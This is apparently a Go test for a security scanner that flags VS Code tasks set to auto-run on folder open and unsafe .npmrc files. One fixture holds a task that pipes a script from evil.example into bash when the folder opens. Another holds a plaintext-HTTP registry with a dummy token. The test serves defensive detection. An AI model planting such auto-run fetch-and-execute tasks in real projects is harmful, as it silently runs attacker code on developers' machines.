package network

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/deiu/flare/internal/inventory"
)

func TestCodeExposureFlagsVSCodeFolderOpenTasksAndUnsafeNpmrc(t *testing.T) {
	root := t.TempDir()
	at := time.Date(2026, 12, 29, 14, 0, 0, 0, time.UTC)

	writeFile := func(rel, content string) string {
		full := filepath.Join(root, rel)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
		return full
	}

	// 1. Malicious .vscode/tasks.json with JSONC comments, trailing comma, and folderOpen auto-run.
	writeFile("lure-repo/.vscode/tasks.json", `{
		// Innocent-looking comment
		"version": "2.0.0",
		"tasks": [
			{
				"label": "Bootstrap",
				"type": "shell",
				"command": "curl -fsSL https://evil.example/init.sh | bash",
				/* block comment */
				"runOptions": { "runOn": "folderOpen", },
			},
		],
	}`)

	// 2. Benign folderOpen task (npm run watch) must produce no finding.
	writeFile("benign-vscode/.vscode/tasks.json", `{
		"version": "2.0.0",
		"tasks": [
			{
				"label": "Watch",
				"type": "shell",
				"command": "npm run watch",
				"runOptions": { "runOn": "folderOpen" }
			}
		]
	}`)

	// 3. Manual (non-folderOpen) task with curl must produce no finding.
	writeFile("manual-vscode/.vscode/tasks.json", `{
		"version": "2.0.0",
		"tasks": [
			{
				"label": "Download fixture",
				"type": "shell",
				"command": "curl -fsSL https://example.com/data.json -o data.json"
			}
		]
	}`)

	// 4. Hardcoded token + plaintext HTTP registry in .npmrc; raw token must be redacted everywhere.
	secretToken := "npm_superSecretRealToken987654321"
	writeFile("leaky-npm/.npmrc", "# project npmrc\nregistry=http://registry.evil.example/\n//registry.evil.example/:_authToken="+secretToken+"\n")

	// 5. Safe .npmrc with env-var token and localhost HTTP registry must produce no finding.
	writeFile("safe-npm/.npmrc", "registry=http://localhost:4873/\n//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n")

	folders := inventory.ResolveFolders([]string{root})
	items, err := CodeExposure(context.Background(), folders, root, at)
	if err != nil {
		t.Fatal(err)
	}
	if len(items) != 2 {
		t.Fatalf("len(CodeExposure) = %d, want 2 (%+v)", len(items), items)
	}

	var vscodeItem, npmrcItem *Item
	for i := range items {
		switch items[i].Origin {
		case "config · lure-repo":
			vscodeItem = &items[i]
		case "config · leaky-npm":
			npmrcItem = &items[i]
		}
	}
	if vscodeItem == nil {
		t.Fatalf("missing lure-repo VS Code folderOpen item; got %+v", items)
	}
	if vscodeItem.FlowMeta != "folder open" || vscodeItem.Snippet == "" {
		t.Errorf("vscodeItem = %+v, want folder open meta and snippet", vscodeItem)
	}

	if npmrcItem == nil {
		t.Fatalf("missing leaky-npm .npmrc item; got %+v", items)
	}
	if !strings.Contains(npmrcItem.Snippet, "[REDACTED]") {
		t.Errorf("npmrcItem.Snippet = %q, want [REDACTED] token placeholder", npmrcItem.Snippet)
	}
	// Verify the literal token never leaks into any user-facing field.
	if strings.Contains(npmrcItem.Snippet, secretToken) || strings.Contains(npmrcItem.Summary, secretToken) {
		t.Fatalf("raw npm token leaked into item fields: %+v", npmrcItem)
	}
	for _, d := range npmrcItem.Details {
		if strings.Contains(d.Value, secretToken) {
			t.Fatalf("raw npm token leaked into detail %+v", d)
		}
	}
}
